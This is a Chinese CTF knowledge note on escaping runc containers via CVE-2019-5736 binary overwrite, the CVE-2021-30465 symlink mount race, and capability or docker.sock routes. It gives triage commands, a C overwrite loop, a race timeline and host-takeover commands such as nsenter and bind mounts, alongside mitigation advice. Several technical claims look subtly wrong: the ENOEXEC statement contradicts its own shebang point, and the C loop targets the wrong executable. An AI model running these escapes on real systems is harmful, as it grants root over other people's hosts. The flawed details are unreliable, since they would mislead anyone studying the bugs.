---
title: "CTF Pwn - runc 容器逃逸与文件描述符继承"
categories: ["pwn"]
topics:
  - "runc create/start/exec 的 init 三段式流程"
  - "/proc/self/exe 与 fd 继承、O_CLOEXEC 语义"
  - "CVE-2019-5736 覆写 runc 二进制"
  - "CVE-2021-30465 符号链接挂载竞争"
  - "runc 版本判定、检测与缓解"
  - "容器内可达逃逸面（caps、fd、socket、cgroup）"
signals:
  - "容器内 /proc/self/exe 指向 runc 或 memfd:runc"
  - "runc --version 输出 1.0.0-rc6 及更早"
  - "/proc/self/fd 下出现指向宿主机 overlay 目录的符号链接"
  - "docker exec 触发的进程 uid 为 0 且能写 /proc/self/exe"
  - "题目提供 config.json + rootfs 的 OCI bundle"
  - "/proc/self/status 的 CapEff 含 CAP_SYS_ADMIN"
  - "mount 输出含 overlay 且 lowerdir 为多个绝对路径"
load_when: "题目给出容器环境、runc 版本、OCI bundle 或 /proc/self/fd 异常链接，需要判断覆写二进制 / 符号链接竞争 / caps 三条逃逸路线时加载本文"
---

# CTF Pwn - runc 容器逃逸与文件描述符继承

> **适用版本**：runc 1.0.0-rc1 至 1.1.x；CVE-2019-5736 影响 ≤1.0.0-rc6（修复于 rc7），CVE-2021-30465 影响 ≤1.0.0-rc94（修复于 rc95）；内核 4.18–6.x 的 /proc 行为差异另注
> **最后更新**：2026-12-13
> **覆盖**：runc 生命周期与 init 三次 exec、/proc/self/exe 与 fd 继承语义、CVE-2019-5736 覆写链、CVE-2021-30465 挂载竞争、版本判定与缓解、CTF 简化题型定位
> **参考**：opencontainers/runc、runtime-spec、NVD、Linux man-pages、Frichetten PoC
> 

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- **看到容器内 `/proc/self/exe` 指向 `runc` 或 `memfd:runc`**：说明当前进程的可执行文件就是 runc 自身（runc 在容器内 re-exec 自己完成 init），这是覆写类漏洞唯一必要的前置条件。
- **看到 `runc --version` 输出 `1.0.0-rc6` 或更早**：说明 CVE-2019-5736 仍未修复；若输出 `1.0.0-rc94` 及以下则 CVE-2021-30465 仍可打，两者版本窗口重叠区（rc1–rc6）优先选覆写路线。
- **看到 `/proc/self/fd/` 下存在指向 `/var/lib/docker/overlay2/...` 的符号链接**：说明有 fd 未带 `O_CLOEXEC` 被继承进容器，可直接以该 fd 为跳板读写宿主文件，不必等内存破坏。
- **看到 `/proc/self/status` 的 `CapEff` 含 `CAP_SYS_ADMIN`（bit 21）**：说明容器接近特权，`mount`、`pivot_root`、`cgroup` 路线全部打开，优先于任何二进制覆写。
- **看到 `Seccomp: 0` 且无 AppArmor profile**：说明 syscall 未过滤，`openat`、`mount`、`setns` 可直接用，PoC 不需要绕 seccomp。
- **看到题目给出 `config.json` + `rootfs/` 的 OCI bundle**：说明考点在 runc 的 spec 解析与 `hooks`/`mounts` 字段，先读 `process.args`、`mounts[].destination`、`linux.namespaces`。
- **看到 `docker exec` 能触发而 `docker run` 不能**：说明利用窗口在 `runc exec` 路径（容器内已有进程，runc 会再次进入容器执行命令），这是 CVE-2019-5736 的标准触发方式。
- **看到 `mount` 输出里 `overlay on / type overlay` 且 lowerdir 是多个宿主机绝对路径**：说明 rootfs 由宿主目录拼成，任何能改写 lowerdir 路径的挂载操作都可能越出容器。
- **看到容器内可直接与 `/var/run/docker.sock` 通信**：说明不需要内存破坏，直接 `docker run -v /:/host` 即可，先确认 socket 权限再决定是否继续打 runc。
- **看到 `/proc/1/cwd` 指向宿主机路径或 `/proc/1/root` 与容器根不同**：说明 PID namespace 未隔离或共享，`nsenter` 可直接取得宿主 shell。
- **看到 `docker exec` 的进程在容器内 `ps` 中显示为 `runc init`**：说明 init 阶段尚未 exec 到目标程序，此刻 `/proc/<pid>/exe` 就是 runc，可直接作为覆写目标。
- **看到 `/proc/sys/kernel/unprivileged_userns_clone` 为 1**：说明普通用户可自建 user namespace，作为覆写失败后的备选原语（mount/挂载类）。

决策树（看到 X → 下一步）：

- **runc ≤ 1.0.0-rc6 且容器内可执行任意二进制（如 `docker exec` 可跑自己的程序）** → 直接走 CVE-2019-5736：把 `/bin/sh` 换成恶意 ELF，等宿主调用 `runc exec` 时覆写 runc。
- **runc ≤ 1.0.0-rc94 且题目允许创建带 volume 的容器** → 走 CVE-2021-30465 符号链接竞争，需要能反复 `docker run -v` 并在宿主上制造 symlink。
- **CapEff 含 CAP_SYS_ADMIN 且 seccomp 未拦 mount** → 先试 `mount --bind / /mnt` + `chroot`，比打 runc 更快。
- **只看到一个可疑 fd** → 用 `readlink /proc/self/fd/N` 定位目标文件，能读就找 flag，能写就改 `/etc/passwd` 或 cron。
- **看到 docker.sock 可写** → 直接 API 建特权容器，不再考虑 pwn 路线。
- **看到 `config.json` 里有 `hooks.prestart`** → 检查 hook 路径是否在容器可写目录，改写即得宿主执行。
- **完全没有版本信息** → 用 `readlink /proc/self/exe` + `runc list` 的行为差异推断（rc7 之后 exe 指向 memfd），再决定分支。
- **只有可疑 fd、没有版本** → 直接以 `/proc/self/fd/N` 试读写，先确认可写性，再决定是否值得构造完整链。

按序补测清单（命中即止）：

1. `cat /proc/self/status | egrep 'Cap|Seccomp|NoNewPrivs'`
2. `runc --version; docker version --format '{{.Server.Version}}'; containerd --version`
3. `readlink /proc/self/exe; ls -l /proc/self/fd/ | head -30`
4. `cat /proc/self/mountinfo | grep -E 'overlay|docker'`
5. `ls -l /var/run/docker.sock; capsh --print`
6. `cat /proc/1/cgroup; cat /proc/1/root/etc/hostname`

## 核心知识点

### runc 的生命周期与 init 三段式

- 入口是 `runc create`（建容器）、`runc start`（启动用户进程）、`runc exec`（在已运行容器里再执行命令）、`runc run`（create+start），四者最终都走 `libcontainer` 的 `Start`/`Exec`。
- 关键调用链：`libcontainer/container_linux.go` 的 `startInitialization` → `nsexec()`（C 代码，`libcontainer/nsenter/nsexer.c`）→ 回到 Go 的 `initProcess.start()`，其中会 `exec` 容器内目标二进制。
- `nsexec()` 分 stage-0/1/2 三次 `clone`/`exec`，每次都要把「自己」重新拉起来，靠的就是 `/proc/self/exe`；这就是所有覆写类漏洞的物理基础。
- runc 在进入容器命名空间后，仍以「runc 的身份」存在于容器内（同一进程的不同阶段），所以容器内 `ps` 能看到 `runc init`，`/proc/<pid>/exe` 指向 runc。
- `runc exec` 并不新建容器，而是 `setns` 进已有 namespace 后再 `exec`，因此宿主的 runc 二进制在容器内可被短暂访问——窗口极短但可放大。
- 只在 `runc run` 首次启动时有的窗口（容器进程尚未 exec）无法被容器内代码利用；`runc exec` 的窗口由容器内进程主动触发，才是可利用面。
- `config.json` 的 `process.args` 决定 exec 的目标程序，攻击者能改 `/bin/sh` 就意味着能控制「runc 将要 exec 的二进制」，从而在该二进制里第一时间接触 `/proc/self/exe`。
- `runc init` 的第三段参数包含 `_LIBCONTAINER_INITTYPE`（`standard`/`setns`）、`_LIBCONTAINER_INITPIPE`、`_LIBCONTAINER_STATEDIR`；`setns` 类型正对应 `runc exec`，也是唯一能由容器内进程主动触发的分支。
- `runc list` 读的是 `--root` 下的 state 目录（默认 `/run/runc` 或 `/var/run/docker/runtime-runc/...`）；能读到 state 说明调用 runc 的用户与容器进程共享 mount ns，可据此确认 namespace 关系。

### /proc/self/exe 与 fd 继承语义

- `/proc/self/exe` 是内核提供的 magic link，解析为调用进程的 `mm->exe_file`；对它 `open(O_RDONLY)` 得到可执行文件本身，`O_WRONLY` 则受 `ETXTBSY` 约束（有进程正在执行该 inode 时不可写）。
- fd 继承由 `O_CLOEXEC` 决定：父进程 `dup` 出来的 fd 若未设 `FD_CLOEXEC`，`execve` 后仍保留在子进程，容器内即可通过 `/proc/self/fd/N` 访问到宿主打开的文件。
- `/proc/self/fd/N` 本质是符号链接，`open("/proc/self/fd/3")` 等价于重新打开 fd 3 指向的 inode，这是「有 fd 无法直接读」时的标准绕过方式。
- `runc` 自己在 exec 目标程序前会打开 `/proc/self/exe` 作为「回退路径」，并在 `exec` 后关闭；关闭前的这段时间里，目标进程已经可以访问该文件描述符。
- `ETXTBSY` 的真正含义是「inode 上有活跃的写者或执行者」：只要 runc 进程还在执行该 inode，写就会失败，因此利用必须等 runc 进程退出或关闭 fd，而 fd 关闭发生在 `execve` 之后——这就是利用的时间窗口。
- `memfd_create` 场景下 `/proc/self/exe` 指向 `memfd:runc (deleted)`，此时不能按路径覆写磁盘文件，只能按 fd 号（`/proc/<pid>/fd/<n>`）覆写同一 memfd。
- 容器内 `/proc/self/fd` 的可见性受 `hidepid` 与 ptrace 权限影响：`hidepid=2` 时看不到别的进程的 fd，只能看自己。
- 内核 5.x 起 `/proc/<pid>/fd` 的 `readlink` 受 `ptrace_may_access` 约束，容器内读不到宿主进程 fd；但 `/proc/self/fd` 永远可用，因此「自建未设 CLOEXEC 的 fd 再 exec」是更稳的构造方式。

```bash
# 快速盘点继承进来的 fd
ls -l /proc/self/fd/ 2>/dev/null | awk '{print $9, $10, $11}'
for f in /proc/self/fd/*; do
  t=$(readlink "$f"); case "$t" in *docker*|*overlay*|*runc*) echo "HIT $f -> $t";; esac
done
```

### CVE-2019-5736：覆写 runc 二进制

- 根因：runc 在容器内以「同一可执行文件」的身份重新执行，且容器内进程能打开 `/proc/self/exe` 写入，导致攻击者可以替换宿主上的 runc 二进制。
- 完整链条：① 容器内把 `/bin/sh`（或任何会被 `docker exec` 调用的程序）替换为恶意 ELF → ② 宿主执行 `docker exec <c> /bin/sh`，runc 进入容器并 `execve` 该恶意程序 → ③ 恶意程序打开 `/proc/self/exe`（指向 runc）并持有 fd → ④ 恶意程序退出，runc 关闭 fd、进程结束，写锁释放 → ⑤ 已在等待的写线程把 shell 脚本写入该 inode → ⑥ 下一次宿主执行任何 `runc` 命令，脚本以 root 运行。
- `ETXTBSY` 绕过的标准做法：在打开失败时循环重试（`usleep` 后 `open` 再来），并把 fd 留给 fork 出的子进程，让写操作发生在 runc 退出之后。
- 恶意 ELF 通常同时做两件事：把自己作为 `/bin/sh` 的替代（保持容器可用），并在 `main` 一开始就去抢 `/proc/self/exe` 的写 fd。
- 覆写内容一般是 `#!/bin/sh\n<任意命令>\n`，因为 runc 是 ELF，直接写成脚本会让其「可执行」但不可解析——但脚本首行 `#!` 会被内核当作解释器指令，而 runc 被 `execve` 时是 ELF 解析，**所以必须覆写为同样可被 execve 的 ELF 或保持 ELF 头的 shellcode**；实践中用「把 shell 脚本伪装成 ELF 头」不可行，PoC 采用「原地写入一个小的静态 ELF」。
- 版本窗口：runc 1.0.0-rc6 及更早；同时受影响的还有 Docker（≤18.09.1）、containerd（≤1.2.1）、Podman 等调用 runc 的运行时。rc7 起 runc 把自身复制到 `memfd` 再执行，`/proc/self/exe` 不再指向磁盘二进制。
- 检测特征：宿主机上 `/usr/bin/runc` 的 mtime 异常、`sha256` 与包管理器记录不符、`runc` 被 `exec` 时输出异常脚本内容；容器内出现 `#!/bin/sh` 开头的 `runc` 文件即命中。
- 加固：升级到 rc7+、`docker exec` 前校验 runc 哈希、用只读挂载保护 `/usr/bin/runc`、开启 `no_new_privs` 与 AppArmor 限制 `open` 路径。
- 真实 PoC 会用 `#!/proc/self/exe` 作脚本首行：宿主把该脚本当容器内程序执行时，内核按 shebang 再次 exec `/proc/self/exe`（即 runc），形成「runc 执行 runc」的递归，既扩大窗口又能绕过部分路径检查。
- 覆写后必须保留可执行位，且内容要能被 `execve` 当作 ELF 解析；只写 shell 脚本会得到 `ENOEXEC`，除非内核走 shebang 且首行指向解释器。

```c
/* 最小覆写循环：编译后替换容器内 /bin/sh，等 docker exec 触发 */
int main(void) {
    for (int i = 0; i < 500; i++) {
        int fd = open("/proc/self/exe", O_WRONLY | O_TRUNC);
        if (fd >= 0) {
            write(fd, elf_payload, elf_len);   /* elf_payload 为静态小 ELF */
            close(fd);
            break;
        }
        usleep(1000);                          /* ETXTBSY：等 runc 关闭 fd */
    }
    execl("/bin/sh", "sh", "-i", NULL);        /* 保持容器可用 */
    return 0;
}
```

### CVE-2021-30465：符号链接挂载竞争

- 根因：runc 在处理 `mounts` 时先 `stat`/解析源路径、再执行 `mount`，两步之间路径可被替换为符号链接，导致 mount 的源指向容器内可控目录，进而把宿主路径 bind 进容器或反向写出。
- 触发前提：能创建容器（或能控制 `config.json` 的 `mounts`）、能在宿主机上摆放 symlink、能制造竞争窗口（反复 `runc run`/`docker run`）。
- 竞争的关键对象是 `/proc/self/fd/<n>` 这类「已经打开但路径可变」的目录 fd：runc 用 `openat` 打开父目录后，攻击者把父目录换成符号链接，后续 `mount` 就落到宿主路径。
- 修复方向（rc95）：在挂载前用 `filepath-securejoin` 把源路径解析到最终 inode，并对 `..`/symlink 做二次校验；同时把 mount 操作限制在已打开的目录 fd 上。
- 判据：目标 runc ≤ rc94 且题目允许「反复创建容器」+「容器内可写目录被用作挂载源」，此时才值得投入竞争脚本。
- 竞争成功率与 CPU 核数、`mount` 路径深度相关；CTF 里通常把窗口放大（例如把 `mount` 目标放在 FUSE 或慢速文件系统上），否则需要数千次尝试。
- 竞争失败的典型表现是 `mount: too many levels of symbolic links` 或 `EBUSY`，据此可判断窗口是否打开。
- 该竞争需要攻击者能在宿主机上摆放 symlink；CTF 里通常由「容器内可写 volume 映射到宿主 `/tmp`」提供这一条件。
- rc95 起 `mount` 的源路径会先被 `securejoin` 解析成真实 inode 再挂载；判据是在 rc95+ 上同一脚本只得到 `ENOENT` 或重复挂载失败。

```text
时间线：
  runc: openat(dirfd, "src", O_PATH)  ---+
                                         |  攻击者: rename(src -> src.bak)
  runc: mount(".../src", dst, ...)  <----+  symlink("/", "src")
结果：源被解析成宿主根，容器内 dst 变成宿主根的 bind mount
```

### 容器内其他可达逃逸面

- **CAP_SYS_ADMIN**：可直接 `mount --bind / /mnt`、`pivot_root`、写 `/proc/sys`，是无内存破坏时最快的路线；判据只看 `CapEff` 第 21 位。
- **docker.sock**：`ls -l /var/run/docker.sock` 可写即可用 API 起 `--privileged -v /:/host` 容器，等价于宿主 root。
- **cgroup v1 `release_agent`**：容器内若能写 `cgroup.procs` 且能 mount cgroup，可让内核在宿主上以 root 执行 `release_agent` 指定的脚本（详见 cgroup 专题，此处只作交叉引用）。
- **`/proc/sys/kernel/core_pattern`**：特权容器可写该文件，配合 `|/path` 让内核在崩溃时以 root 执行程序。
- **`/proc/<hostpid>/root`**：PID namespace 未隔离或 `--pid=host` 时，直接经 `/proc/1/root` 读写宿主文件系统。
- **`/dev` 与设备节点**：存在 `sda`、`kmsg` 等节点时可读写宿主磁盘/内核日志，等价于逃逸。
- **`nsenter`**：拿到宿主 PID 后 `nsenter -t 1 -m -u -i -n -p -- /bin/sh`，是最干净的「已逃逸」验证手段。
- **`/proc/1/environ` 与 `/proc/1/cmdline`**：PID ns 共享时可直读宿主 init 的环境变量（常含凭据、路径），是比内存破坏更快的突破口。

### 版本判定与缓解矩阵

| 目标特征 | 判定 | 首选动作 |
| --- | --- | --- |
| runc ≤ 1.0.0-rc6，`/proc/self/exe` 指向磁盘 runc | CVE-2019-5736 可用 | 替换 `/bin/sh` + 等 `docker exec` |
| runc 1.0.0-rc7–rc94，exe 指向 memfd | 覆写失效，竞争类可用 | CVE-2021-30465 符号链接竞争 |
| runc ≥ 1.0.0-rc95 | 两类均修复 | 转 caps / socket / cgroup 路线 |
| `CapEff` 含 CAP_SYS_ADMIN | 特权容器 | bind mount + chroot，最快 |
| docker.sock 可写 | 控制面暴露 | Docker API 起特权容器 |
| `/proc/1/root` 可读宿主 | PID ns 未隔离 | 直接读写宿主文件 |

- 版本读取优先级：`runc --version`（若容器内有）> 宿主 `docker info` 的 `Runtimes.runc.version` > 二进制 `strings /usr/bin/runc | grep -m1 'runc version'`。
- `runc --version` 输出形如 `runc version 1.0.0-rc94\ncommit: ...\nspec: 1.0.2-dev`，`spec` 行是 runtime-spec 版本，不要与 runc 版本混淆。
- 缓解清单：升级 runc、`/usr/bin/runc` 只读挂载、开启 seccomp 拦 `open_by_handle_at`/`mount`、`docker exec` 前校验二进制哈希、限制容器内对 `/proc/self/exe` 的写（AppArmor `deny /proc/*/exe w`）。
- 版本判定还要看 `containerd`：`containerd --version` 与其依赖的 runc 版本可能不同，CVE-2019-5736 的修复要求 containerd ≥1.2.2 且 runc ≥rc7 同时到位。

## 攻击链与解题流程

### Step 1 环境画像与版本定位

**目的**：确定当前是否处在可利用版本窗口，并排除「其实已经有更简单路线」的情况。

**命令**：`runc --version 2>/dev/null; docker info --format '{{.Runtimes}}' 2>/dev/null; readlink /proc/self/exe; egrep 'Cap|Seccomp' /proc/self/status`

**失败分支**：容器内没有 runc 也没有 docker CLI 时，读 `/proc/1/cmdline` 与 `/proc/1/root/usr/bin/runc` 的 mtime；再不行就用 `strings` 从 `containerd-shim` 的 `/proc/*/exe` 推断宿主 runtime 版本，最后以行为差异（exe 是否 memfd）作为判据。

### Step 2 选择原语（覆写 / 竞争 / caps）

**目的**：把 Step 1 的版本结论映射到一条可执行原语，避免三条路线同时铺开。

**命令**：`test -w /usr/bin/runc && echo writable; capsh --print | grep cap_sys_admin; ls -l /var/run/docker.sock; cat /proc/self/mountinfo | grep -c overlay`

**失败分支**：`/usr/bin/runc` 不可写且 exe 指向 memfd → 放弃覆写，转 Step 3 的 symlink 竞争；若 `CapEff` 为空且 socket 不可达，说明题目只剩「只读信息泄漏」，改从 `/proc/self/fd` 找宿主路径。

### Step 3 构造原语载荷

**目的**：产出可被目标路径消费的最小载荷（恶意 ELF / 竞争脚本 / 特权容器 spec）。

**命令**：覆写路线 `gcc -static -O2 -o sh payload.c` 后 `cp sh /bin/sh`；竞争路线用 `python3 race.py --src /tmp/x --dst /host`；caps 路线直接 `mount --bind / /mnt && chroot /mnt sh -c 'id'`。

**失败分支**：`gcc` 不可用或静态库缺失 → 改用 `musl-gcc` 或下载现成静态 ELF（离线题通常已给）；`/bin/sh` 被只读挂载保护 → 改替换 `/bin/bash`、`/usr/bin/env` 或 `config.json` 里 `process.args` 指向的任何可写程序。

### Step 4 触发与窗口管理

**目的**：让宿主的 runc 以「执行恶意程序」的方式进入容器，从而打开 `/proc/self/exe`。

**命令**：`docker exec <container> /bin/sh -c 'id'`（外部触发）；或等待题目定时任务执行 `runc exec`；竞争路线则在另一终端循环 `docker run --rm -v /tmp/src:/src ...`。

**失败分支**：宿主从不执行 `docker exec` → 改在容器内主动 `exec` 自己（`/proc/self/exe` 仍指向 runc 的 memfd 时可自触发）；触发被 seccomp 拦截 → 退回 Step 2 的 caps 路线；窗口太短写不进 → 用多线程 + `usleep` 提高命中率。

### Step 5 验证与收敛

**目的**：确认覆写/逃逸成功，并给出可复现证据，而不是「看起来成功了」。

**命令**：`sha256sum /usr/bin/runc; runc --version | head -1; docker exec <c> id`；竞争路线验证 `docker run --rm -v /:/host ... busybox ls /host` 是否能列出宿主根。

**失败分支**：runc 哈希变了但执行无输出 → 覆写内容不是合法 ELF，改回「小 ELF + 命令」模板；竞争路线偶发成功 → 记录成功/尝试比例，把竞争循环改为多进程；始终失败 → 保留 `mountinfo` 差异与 `dmesg` 记录作为结论证据。

## 常见变体与绕过

- **memfd 模式（runc ≥ rc7）**：runc 把自身复制进 `memfd` 再执行，`/proc/self/exe` 指向 `memfd:runc (deleted)`；判据是 `readlink` 输出含 `memfd`，此时磁盘覆写无效，只能按 `/proc/<pid>/fd/<n>` 覆写同一 inode。
- **只读 `/usr/bin/runc`**：`ro` 挂载或 `immutable` 属性；判据是 `open(O_WRONLY)` 返回 `EROFS`/`EPERM`，改打 `/proc/self/fd` 继承或 mount 竞争。
- **`noexec` 的 `/tmp` 与 `/dev/shm`**：容器内无法直接执行上传的 ELF；判据是 `execve` 返回 `EACCES`，改用 `memfd_create` + `fexecve` 或从 `/proc/self/fd/N` 直接执行。
- **AppArmor 拦 `/proc/*/exe`**：profile 里有 `deny /proc/**/exe w`；判据是写返回 `EACCES` 而文件本身可写，改走 `/proc/thread-self/exe`（部分内核/profile 未覆盖该路径）。
- **`docker exec` 被替换为 `containerd-shim` 直连**：exe 指向 shim 而非 runc；判据是 `readlink` 输出 `containerd-shim`，此时覆写对象换成 shim 的二进制或改打 shim 的 `runc` 调用参数。
- **user namespace 映射 root**：容器内 uid 0 映射到宿主 uid 1000；判据是 `/proc/self/uid_map` 非 `0 0 4294967295`，覆写后需确认宿主侧 uid，否则拿到的是受限 root。
- **`hidepid=2`**：看不到其他进程的 `/proc/<pid>/fd`；判据是 `ls /proc/1/fd` 返回 `EPERM`，只用 `/proc/self/*` 路径与自身 fd。
- **rootfs 为只读 overlay**：容器内写 `/bin/sh` 失败；判据是 `touch /bin/x` 返回 `EROFS`，利用点改为「exec 一个已经存在于可写卷上的程序」。
- **目标用 `podman`/`crun` 而非 runc**：`/proc/self/exe` 指向 crun；判据是 `runc --version` 不存在但容器能起，此时 CVE 窗口与 runc 不同，需按 crun 版本单独判定。
- **目标为 K8s 节点**：`crictl info` 或 `/var/lib/kubelet` 可见时，覆写 runc 会同时影响 kubelet 调用；判据是 `ps` 里有 `kubelet` 与 `containerd-shim`，成功后用 `kubectl exec` 触发。
- **`/proc` 被加固（`hidepid=2`、`ProtectProc`）**：部分路径不可读；判据是 `ls /proc/self/fd` 报错，改用 `memfd_create` + `fexecve` 自造执行面。

## 工具与脚本模板

- `runc --version`：读三行输出（version/commit/spec），版本号是判定 CVE 窗口的第一手证据。
- `docker info --format '{{json .Runtimes}}'`：无 runc CLI 时从 Docker 侧拿 runtime 版本。
- `capsh --print`：一次列出 `Current`/`Bounding` caps，比手写 `CapEff` 位运算快。
- `amicontained`（容器安全画像工具）：输出 caps、seccomp、apparmor、namespace 全貌，适合开局。
- `ls -l /proc/self/fd/` + `readlink`：枚举继承 fd，找指向宿主路径的链接。
- `cat /proc/self/mountinfo`：看 `overlay` 的 lowerdir 与 `docker` 相关挂载，判断 rootfs 构成。
- `nsenter -t 1 -m -u -i -n -p -- /bin/sh`：拿到宿主 PID 后的标准收尾命令。
- `unshare -Ur -m`：自建 user+mount namespace 复现挂载行为，用于本地验证竞争脚本。
- `sysdig -p '%proc.pname %proc.name %fd.name' 'openat'`：观察 runc 打开 `/proc/self/exe` 的时序。
- `strace -f -e trace=openat,execve ./poc`：验证本地 PoC 的 fd 打开/关闭顺序是否符合预期。
- `git -C runc log --oneline -- libcontainer/nsenter`：从源码历史定位 `nsexec` 与 exe 处理逻辑的变更点。
- `docker run --rm -v /:/host busybox ls /host`：竞争成功后的最小验证命令。
- `crictl ps -a` / `crictl exec`：K8s 环境下与 `docker exec` 等价，触发路径相同。
- `strace -f -e trace=execve,openat -p $(pgrep -o runc)`：在宿主侧观察 runc 打开 `/proc/self/exe` 的瞬间，用于校准重试节奏。

```python
#!/usr/bin/env python3
# 依赖：标准库。功能：在容器内枚举 fd 与 /proc 逃逸面，输出可直接用于判定的清单
import os, re, glob, subprocess

def sh(cmd):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True,
                              text=True, timeout=5).stdout.strip()
    except Exception:
        return ''

hits = []
for fd in glob.glob('/proc/self/fd/*'):
    try:
        tgt = os.readlink(fd)
    except OSError:
        continue
    if any(k in tgt for k in ('docker', 'overlay', 'runc', '/host')):
        hits.append((fd, tgt))

status = sh('grep -E "^(CapEff|Seccomp|NoNewPrivs)" /proc/self/status')
exe = sh('readlink /proc/self/exe')
runc = sh('runc --version 2>/dev/null | head -1')

print('[exe]', exe)
print('[runc]', runc)
print('[status]', status.replace('\n', ' | '))
for fd, tgt in hits:
    print('[fd]', fd, '->', tgt)
print('[sock]', sh('ls -l /var/run/docker.sock 2>/dev/null'))
print('[mount]', sh("grep -c overlay /proc/self/mountinfo"))
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 覆写后 runc 报 `cannot execute binary file` | 写入的内容不是合法 ELF，runc 被 execve 时无法解析 | 覆写为静态小 ELF（保留 `\x7fELF` 头），不要写成 shell 脚本 |
| `open("/proc/self/exe", O_WRONLY)` 一直 `ETXTBSY` | runc 进程仍在执行该 inode | 循环重试 + `usleep`，或把写操作交给 fork 出的子进程在父进程退出后执行 |
| 覆写成功但宿主无反应 | 覆写的是容器内副本 / memfd，不是宿主磁盘二进制 | 用 `readlink /proc/self/exe` 确认是否 `memfd`，memfd 路线改按 fd 号覆写并等待下一次 exec |
| `docker exec` 后容器内看不到自己的程序 | `/bin/sh` 已被替换但 `process.args` 指向其他路径 | 同时替换 `process.args` 实际调用的程序，或改 `config.json` |
| 竞争脚本 100% 失败 | 窗口太窄或目标文件系统太快，`mount` 已完成解析 | 把挂载源放到慢速文件系统、增加并发、确认 runc ≤ rc94 |
| `capsh` 显示有 CAP_SYS_ADMIN 但 mount 失败 | seccomp 或 AppArmor 单独拦截了 `mount` | 查 `/proc/self/status` 的 `Seccomp` 与 `/sys/kernel/security/apparmor`，改走 fd 路线 |
| 版本判定为 rc6 但 PoC 无效 | 发行版打了 backport，二进制字符串未更新 | 以发行版安全公告与 `runc` 二进制的行为（exe 是否 memfd）为准 |

验证判据（满足才算成立）：

- 验证：`sha256sum /usr/bin/runc` 在触发前后发生变化，且新内容以 `\x7fELF` 开头，才算覆写成功。
- 验证：`readlink /proc/self/exe` 在触发瞬间返回 `memfd:runc (deleted)`，才能断言走的是 memfd 分支而非磁盘分支。
- 验证：竞争路线中 `docker run --rm -v /:/host busybox ls /host` 能列出宿主根目录，才算逃逸而非仅仅挂载失败。
- 验证：`CapEff` 的 bit 21 为 1 且 `mount --bind` 返回 0，才能把 caps 作为主路线。
- 验证：`/proc/self/fd/N` 的 `readlink` 指向容器外路径且 `open` 成功读到内容，才算 fd 继承可被利用。
- 验证：`/proc/self/uid_map` 为 `0 0 4294967295` 时，覆写得到的 root 才是宿主 root，否则只是 namespace 内的 root。

## 进阶方向

- 在 runc rc6 与 rc7 上分别抓 `openat`/`execve` 时序（`strace -f -tt`），量化「exe 打开到关闭」的毫秒级窗口，验证重试次数的理论上限。
- 复现 memfd 分支：在 rc7+ 上确认 `/proc/<pid>/fd/<n>` 是否仍可写，若能写则说明修复不完整，可延伸出新的利用变体。
- 对 CVE-2021-30465 做成功率建模：固定 CPU 核数，改变 `mount` 路径深度与文件系统类型，画出「尝试次数-成功率」曲线，找出 CTF 环境下的最小尝试数。
- 研究 `config.json` 的 `hooks`（`prestart`/`poststart`）在 OCI 规范中的执行上下文（宿主还是容器），据此判断 hook 路径可写是否等价于宿主执行。
- 对比 crun / youki 的 `init` 实现：它们是否也 re-exec 自身、是否使用 memfd，归纳「同类运行时」的覆写面。
- 把本文的 fd 枚举脚本扩展成「逃逸面打分器」：按 caps、fd、socket、mount 四类打分并输出推荐路线，用于比赛开局 30 秒决策。
- 在 gVisor（`runsc`）与 WSL2 环境下重复本文实验：`/proc/self/exe` 语义不同，可验证「哪些结论依赖真内核」，并据此修正判据表。

## 参考来源

- opencontainers/runc 项目仓库，https://github.com/opencontainers/runc （访问于 2026-12-13）
- opencontainers/runc 安全公告列表，https://github.com/opencontainers/runc/security/advisories （访问于 2026-12-13）
- OCI Runtime Specification，https://github.com/opencontainers/runtime-spec （访问于 2026-12-13）
- NVD，CVE-2019-5736（runc 容器逃逸），https://nvd.nist.gov/vuln/detail/CVE-2019-5736 （访问于 2026-12-13）
- NVD，CVE-2021-30465（runc 符号链接挂载竞争），https://nvd.nist.gov/vuln/detail/CVE-2021-30465 （访问于 2026-12-13）
- Frichetten，CVE-2019-5736 PoC 仓库，https://github.com/Frichetten/CVE-2019-5736-PoC （访问于 2026-12-13）
- Linux man-pages，namespaces(7)，https://man7.org/linux/man-pages/man7/namespaces.7.html （访问于 2026-12-13）
- Linux man-pages，proc(5)（/proc/pid/fd 与 /proc/pid/exe 语义），https://man7.org/linux/man-pages/man5/proc.5.html （访问于 2026-12-13）
